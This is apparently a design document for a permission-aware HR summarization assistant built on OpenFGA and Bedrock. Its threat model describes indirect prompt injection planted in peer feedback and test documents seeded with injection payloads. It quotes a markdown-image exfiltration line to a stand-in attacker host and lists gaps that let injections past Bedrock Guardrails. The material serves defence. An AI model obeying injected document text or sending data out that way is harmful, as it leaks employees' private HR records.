# Design: the permission-aware HR assistant

A manager asks for a summary of a direct report's feedback and gets a cited answer built only
from documents they may see; a peer asking the same question gets nothing they may not see. Access
is decided by OpenFGA on every request, never by the index and never by the model. Built and
tested: the authorization model, the permission-aware retriever and the leak test (16,146
restricted user x document pairs, 0 leaks, in CI), and since Week 4 the API, login, the cited
summarizer and the page, deployed on AWS.

## Architecture

```mermaid
flowchart LR
    user([Manager in a browser]) -->|JWT from Cognito| api[API Gateway<br/>JWT authorizer]
    api --> app[FastAPI on Lambda]
    app -->|1 ListObjects<br/>3 BatchCheck| fga[(OpenFGA)]
    app -->|2 Retrieve<br/>doc_id in ...| kb[Bedrock Knowledge Base]
    kb --> vec[(S3 Vectors index)]
    app -->|4 Converse| llm[Claude Haiku 4.5]
    app -->|summary + citations| user

    subgraph ingest [Ingest]
        corpus[Documents + ACLs] --> chunks[Contextual chunks in S3] -->|sync| kb
        corpus -->|tuples| fga
    end
```

| Part | Role | Status |
|---|---|---|
| OpenFGA | The only source of access decisions | Built; on AWS a Lightsail container ([ADR-003](adr-003-openfga-hosting.md)) |
| Bedrock KB on S3 Vectors | Finds relevant chunks; filtered on `doc_id` | Built ([ADR-002](adr-002-bedrock-kb-vs-pgvector.md)) |
| `retrieval.secure.secure_retrieve` | Filter before, check after | Built; leak test in CI |
| FastAPI on Lambda, Cognito | Verified caller identity, the API | Built; deployed with managed login |
| Haiku 4.5 summarizer | Cited summary of authorized chunks | Built; citation check in code |
| React page on S3 + CloudFront | Summary with citations that open their sources | Built |

One request, end to end:

```mermaid
sequenceDiagram
    participant U as Caller
    participant A as API (Lambda)
    participant F as OpenFGA
    participant K as Bedrock KB
    participant M as Haiku 4.5
    U->>A: POST /summaries/e017 (JWT)
    A->>A: caller = JWT subject, never the request body
    A->>F: ListObjects(caller, viewer, document)
    F-->>A: visible doc ids (12 to 148)
    A->>K: Retrieve(query, doc_id in ids), 1 call per 100 ids
    K-->>A: top chunks
    A->>F: BatchCheck(caller, viewer, each doc), higher consistency
    F-->>A: allowed / denied
    A->>M: summarize allowed chunks only
    M-->>A: [{claim, doc_ids}]
    A->>A: drop any citation outside the allowed set
    A-->>U: summary with citations
```

## The authorization model, and why ReBAC

Who may read an HR document depends on the reader's relationship to its subject:

| Visibility | Subject | Manager chain | HR partner | Peer group |
|---|---|---|---|---|
| `self` | yes | no | no | no |
| `manager_chain` | yes | yes | yes | no |
| `hr_only` | no | no | yes | no |
| `peer_shared` | yes | yes | yes | yes |

The author always sees their own document. In OpenFGA this is a handful of relations
(`packages/authz/src/authz/model.fga`):

```
type employee
  relations
    define manager: [employee]
    define chain: manager or chain from manager   # every manager above, transitively
    define hr_partner: [employee]
    define peer: member from peer_group
    define itself: [employee]                     # one tuple per employee: e017#itself@e017
    define can_summarize: itself or chain or hr_partner

type document
  relations
    define can_read_mc: about_mc or chain from about_mc or hr_partner from about_mc
    define viewer: author or can_read_self or can_read_mc or can_read_hr or can_read_peer
```

Who may *ask* for a summary is a separate, narrower rule: `can_summarize` allows the employee,
their manager chain and their HR partner. A peer may read someone's `peer_shared` feedback but
gets 403 when asking for a summary of it. The API checks `can_summarize` before any retrieval,
and what the summary may draw on is still decided per document. OpenFGA cannot compare a user
with an object, so "the employee themselves" is an `itself` tuple written for every employee.

**Why relationship-based (ReBAC):** the rule is a relationship ("someone above the subject in
the reporting chain"), not a role or a fixed attribute.

- **RBAC** can say "managers read reviews" but not "*this* manager reads *these* reviews".
- **ABAC** with a reader list stored on each document copies the org chart into every
  document. A reorg then rewrites thousands of ACLs, and every copy can go stale.
- **ReBAC** stores the org chart once. A manager change is one tuple, and `chain` recomputes
  everyone's access on the next query. OpenFGA answers both questions the retriever needs:
  *may X read D?* (`Check`) and *which documents may X read?* (`ListObjects`).

**Why not Cedar.** Cedar can express the hierarchy: make each employee's manager its parent
entity, then test `resource.subject in principal`. Its default-deny, forbid-wins semantics also
fail closed, which is attractive. But Cedar evaluates one request against the entities passed in with it, so the
caller must send the relevant slice of the org chart every time. It has no built-in equivalent
of `ListObjects` (partial evaluation is experimental), and that list is what the pre-filter is
built from. A Cedar version was a stretch goal; it was cut, and no ADR was written.

**Evidence:** OpenFGA agrees with the independent Python oracle on all 17,760 user x
document pairs (60 x 296), and a deliberately broken model fails that test.

## Filter before retrieval, check after

1. **Filter before.** `ListObjects` gives every document the caller may view. The KB is
   queried with `doc_id in [those ids]`, so the top results are ones the caller may see.
   S3 Vectors takes at most 100 filter values a query, so longer lists are split, one Retrieve
   per 100, merged by score.
2. **Check after.** `BatchCheck` re-checks every returned document at OpenFGA's freshest read.
   This is the authorization: anything denied is dropped and logged, never shown.

**Why both.** Each alone fails in a known way:

| Approach alone | Fails when | Here |
|---|---|---|
| Check after only (overfetch, then filter) | Few documents are visible: most of the top k is denied and dropped | An IC sees 12 to 17 of 296 documents (about 5%); the top 10 would be mostly someone else's |
| Filter before only | The KB misapplies the filter, or access changes after `ListObjects` | The filter is a list, fixed at the moment it was built |

So the filter provides relevance (the top 10 are all usable) and the check provides
correctness. The leak test proves the check stands on its own: a fake KB that ignores the filter
and returns every chunk to every employee still leaks nothing, because the check removes exactly
the documents the oracle denies (16,146 pairs, no canary token reaches a caller).

**Cost per query:** 1 `ListObjects`, ceil(visible / 100) `Retrieve` calls and 1 `BatchCheck`.
Here that is 1 or 2 Retrieve calls (the 2 HR partners and 2 directors see 148 documents each).
It grows linearly with what the caller can see; [ADR-002](adr-002-bedrock-kb-vs-pgvector.md)
lists the point at which that stops being acceptable.

## ACL staleness and re-indexing

The usual weakness of a vector index with ACL metadata is that the ACLs are only as fresh as
the last sync. This design takes the index's ACL copy out of the authorization path:

- **Access changes are live.** The pre-filter is built from OpenFGA on every request and filters
  on `doc_id`, not on ACL fields stored in the index. A manager change or a revoked share is read
  on the very next query, whatever the index holds.
- **Revocation during a request is caught.** Access revoked after `ListObjects` but before the
  answer fails the after-check, which reads at `HIGHER_CONSISTENCY`. Tested:
  `test_access_revoked_mid_query_is_caught` removes a manager tuple mid-query, and the
  report's documents are denied.
- **Content still lags.** The KB indexes only what a sync (or a per-document ingest) has
  processed, and nothing triggers one automatically. A new document is not findable until then;
  a deleted one stays in the index until then, but is invisible once its tuples are gone.

## Managing tuples

OpenFGA is the only place the app reads access from, so its tuples must track the org and the
documents as they change. The tests build a fresh store with `authz.fga.load()`. A deployed
app reads the store named `hr-assistant`, which `authz reconcile` keeps at the current model and
the 886 tuples computed from `org.json` and the document metadata. It follows the six rules
below.

1. **Sources of truth.**
   - Org relations (`manager`, `hr_partner`, peer-group membership) belong to the HR system,
     `org.json` here, and are mirrored into OpenFGA.
   - Document relations (`author`, `about_*`) are written by the app, which creates the documents.
   - Nothing else grants access. The KB's stored ACL fields are never read for authorization
     ([ADR-002](adr-002-bedrock-kb-vs-pgvector.md)).
2. **Order writes so a failure hides, never exposes.**
   - New document: write its tuples, then ingest it into the KB. A document indexed without
     tuples is invisible: `ListObjects` never returns it and `BatchCheck` denies it.
   - Deleted document: delete its tuples, then remove it from the KB. Access ends at the first
     step, however long the second takes.
3. **Manager change: one atomic write.** Delete `employee:old manager employee:x` and write
   `employee:new manager employee:x` in a single `Write` call; OpenFGA applies both or neither.
   Everyone above the new manager gains access and everyone above the old one loses it, because
   `chain` is computed, not stored: one tuple changes, not one ACL per document. A peer-group
   change works the same way, on `member`.
4. **Reconciliation catches drift.** `tuples(org, acls)` computes the desired state.
   `authz reconcile` finds the store by name (creating it if missing), writes `model.json` as a
   new model version if it differs from the store's latest, reads every tuple, and compares the
   two sets. It deletes what is extra, then writes what is missing, at most 100 changes per
   `Write`. Deletes go first, so a run that fails part way leaves less access, never more; a
   small drift, such as a manager change, lands in one atomic `Write`. It prints every change
   (counts by relation past 50), so drift is visible, not silently fixed. `--dry-run` changes
   nothing and exits 1 on drift. It runs after every deploy or OpenFGA restart
   ([ADR-003](adr-003-openfga-hosting.md)), nightly, and after every HR import.
5. **Model changes are tested before they reach the store.** The store loses its model ids on
   every restart (ADR-003), so an id pinned in configuration would not survive. The model on
   `main` is the deployed model instead: CI runs `fga model test` and the oracle agreement
   tests against `model.json` before merge, reconcile writes it, and the app reads the store's
   latest model when a Lambda container starts. Rolling back means reverting `model.fga` and
   running reconcile; no tuples move.
6. **Audit.** OpenFGA's `ReadChanges` API is an ordered log of every tuple written or deleted,
   with its time. It does not record who made the change, so the app and the reconcile job log
   the actor and reason for each write they make. Together they answer "who lost access to
   this document, when, and why".

## Never let the model decide access

- **Identity comes from the verified token.** The caller is the `username` of a Cognito access
  token validated by API Gateway, never a field in the request body and never an argument the
  model produces. Users are seeded with their employee id as username, which Cognito never lets
  change; an ID token (`token_use` "id") gets 401. A custom attribute was rejected: it sits in
  the ID token only, and users can rewrite their own custom attributes unless the app client
  forbids it. This closes the confused-deputy path where injected text asks for someone else's
  documents.
- **Authorize before augmenting the prompt.** The model only ever sees chunks the caller may
  read, so nothing it is tricked into repeating exceeds the caller's own access.
- **Citations are checked in code.** Every `doc_id` the model cites must be in the authorized,
  retrieved set; anything else is dropped (Week 4).
- **Tools check permissions themselves** (Week 6). Each agent tool calls OpenFGA with the
  verified caller from the invocation state, never with an identity from the model.

## Threat model

The assistant has all three legs of Willison's lethal trifecta: **private data** (HR
documents), **untrusted content** (peer feedback written by colleagues; about 5% of the synthetic
peer-feedback documents carry injection payloads) and **a way to communicate outward** (the page
that renders the answer). Detecting injections is probabilistic, so the leg we cut
deterministically is the outward one: the answer renders as plain text, with no Markdown images
or HTML, and every link is built in code from a retrieved `doc_id`, never taken from model
output.

Mapped to the [OWASP Top 10 for LLM Applications 2026](https://genai.owasp.org/top-10-for-llm-applications-2026/):

| Threat | OWASP 2026 | How it reaches us | Control | Status |
|---|---|---|---|---|
| A caller retrieves another employee's documents | LLM09 Vector and Embedding Weaknesses | Shared index; a query near someone else's review | Filter on OpenFGA's list, check every result after | Built; 16,146 pairs, 0 leaks, in CI |
| Indirect prompt injection | LLM01 Prompt Injection | A colleague writes a payload into peer feedback (`manager_chain`); it reaches everyone who can read it: the subject, their manager chain, their HR partner. A payload in someone's own goals (`peer_shared`) would reach their peers too | Summarize each document in its own call (map-reduce), so one payload cannot steer another document's summary; no tools in the summarizer; plain-text output. Detection on top: each map call says whether its document holds instructions to an AI, and code returns those ids in `flagged` and logs a warning (probabilistic, so a signal, not the control) | Week 4 (summarizer, flags), Phase 5 red-team eval |
| Injection exfiltrates the victim's data | LLM10 Improper Output Handling, LLM02 | `![](https://attacker/?d=...)` rendered by the page leaks data on load | Plain-text rendering, links built in code, CSP `img-src 'self'; connect-src 'self'` | Week 4 |
| Blast radius of a successful injection | LLM02 Sensitive Information Disclosure | The injection runs with the victim's authority: 12 to 17 documents for an IC, 148 for an HR partner | Retrieval is scoped to the caller, so impact is bounded by their access; HR partners and directors are the high-value targets | Built (scoping); noted for monitoring |
| HR text in logs and traces | LLM02 | Prompts and retrieved chunks in Bedrock invocation logs, CloudWatch, Langfuse: a second copy of the corpus with a weaker ACL | Invocation logging off, or routed to CloudWatch with a data-protection policy. The app log holds ids and counts: never prompts, completions or document text, and the user's question only as a length and hash. The raw question goes to the trace store, with access control and short retention | Week 4, Phase 5 |
| Extracting hidden context | LLM08 Hidden Context Exposure | Asking the model to repeat its instructions or the retrieved context | No secrets in the system prompt; the context holds only what the caller may already read | By construction |
| Over-reaching agent tools | LLM03 Excessive Agency | An agent tool fetches feedback for an employee the model names | Each tool checks OpenFGA with the verified caller; read-only tools | Week 6 |
| Fabricated or unsupported claims | LLM07 Misinformation | The summary asserts something no document says | Structured `{claim, doc_ids}` output, citation check, unsupported-claim rate in evals | Week 4, Phase 5 |
| Runaway cost | LLM06 Unbounded Consumption | Agent loops, large requests | Budget hook, API Gateway throttling | Week 6 |

Not covered by this design: poisoning a document's *content* to bias summaries (LLM05). Any
employee can write feedback, so in this system it shows up as injection or misinformation and is
handled there.

Any denial in the after-check is alerted on. With a working pre-filter it should be zero, so a
nonzero count means the KB misapplied a filter or access changed mid-request.

## Bedrock Guardrails blind spots

Guardrails are defense in depth for PII and injection detection. They are probabilistic, so they
are never used for authorization. Their documented gaps:

- **Retrieved references are not filtered** by `RetrieveAndGenerate`. We call Retrieve and
  Converse separately, so a guardrail sees retrieved text only if we pass it through one.
- **The prompt-attack filter only evaluates content inside input tags**, and never tool results
  or tool definitions. An injection arriving through retrieval or a tool passes untagged.
- **No employee-ID entity type.** Identifiers like `e017` need a custom regex filter.
- **Tool use is not filtered** by the sensitive-information filter.
- **Logs are not masked.** Invocation logs hold the raw input, and a guardrail trace shows the
  raw PII it matched. Masking applies to the response, not to what was logged.
- **Prompt-leakage detection** is only in the Standard tier.

## Open questions

- **`ListObjects` limits.** At most 1,000 results within a 3-second deadline on server defaults.
  `list_viewable` fails loudly at the cap rather than truncating. Fine at 148, not at 10,000.
- **Canary coverage.** Only the chunk holding a document's `Reference:` line carries its canary,
  so the canary check alone would miss a denied document's other chunks. The leak test also
  checks every returned `doc_id` against the oracle, which catches them. Since Phase 5,
  `/summaries` skips header chunks (`skip_headers`: a title and a reference code gave the
  summarizer nothing to cite, see `evals/taxonomy.md`). So no canary reaches the model, and a
  canary check on a summary (`scripts/walkthrough_check.py`) can no longer fail: it detects
  nothing. The retrieval leak tests still see canaries, because they do not skip headers. As a
  side effect, a planted injection that asks for every `CANARY-` code has none to list. A copy
  check replaces the canary check on summaries (`hr_synth.copies`, used by
  `scripts/walkthrough_check.py`, `scripts/eval_checks.py` and the `copy_leaks` gate): a summary fails if it shares 12
  words in a row with a document the caller may not read, and with no text the caller may read
  (context prefixes included). Clean summaries share up to 9 words with such documents, because
  documents, prefixes and summaries are all LLM-written; 12 gave 0 false alarms on 60 outputs and
  caught 60 of 60 planted sentences.
- **Managed KB ACLs.** The Managed Knowledge Base can filter by connector ACLs, but AWS calls it
  "ACL-aware filtering, not a security boundary". It would replace the pre-filter at most, never
  the check.

## Sources

- [OWASP Top 10 for LLM Applications 2026](https://genai.owasp.org/top-10-for-llm-applications-2026/) (official list, 2026-08-03)
- [OpenFGA: Search with Permissions](https://openfga.dev/docs/interacting/search-with-permissions) and [RAG Authorization](https://openfga.dev/docs/modeling/agents/rag-authorization)
- [AWS Security Blog: data authorization for generative AI, part 2](https://aws.amazon.com/blogs/security/implement-effective-data-authorization-mechanisms-to-secure-your-data-used-in-generative-ai-applications-part-2) and [Authorizing access to data with RAG implementations](https://aws.amazon.com/blogs/security/authorizing-access-to-data-with-rag-implementations)
- Bedrock Guardrails: [sensitive information filters](https://docs.aws.amazon.com/bedrock/latest/userguide/guardrails-sensitive-filters.html), [prompt attacks](https://docs.aws.amazon.com/bedrock/latest/userguide/guardrails-prompt-attack.html), [RetrieveAndGenerate](https://docs.aws.amazon.com/bedrock/latest/userguide/kb-test-retrieve-generate.html)
- Simon Willison, [The lethal trifecta](https://simonwillison.net/2025/Jun/16/the-lethal-trifecta/)
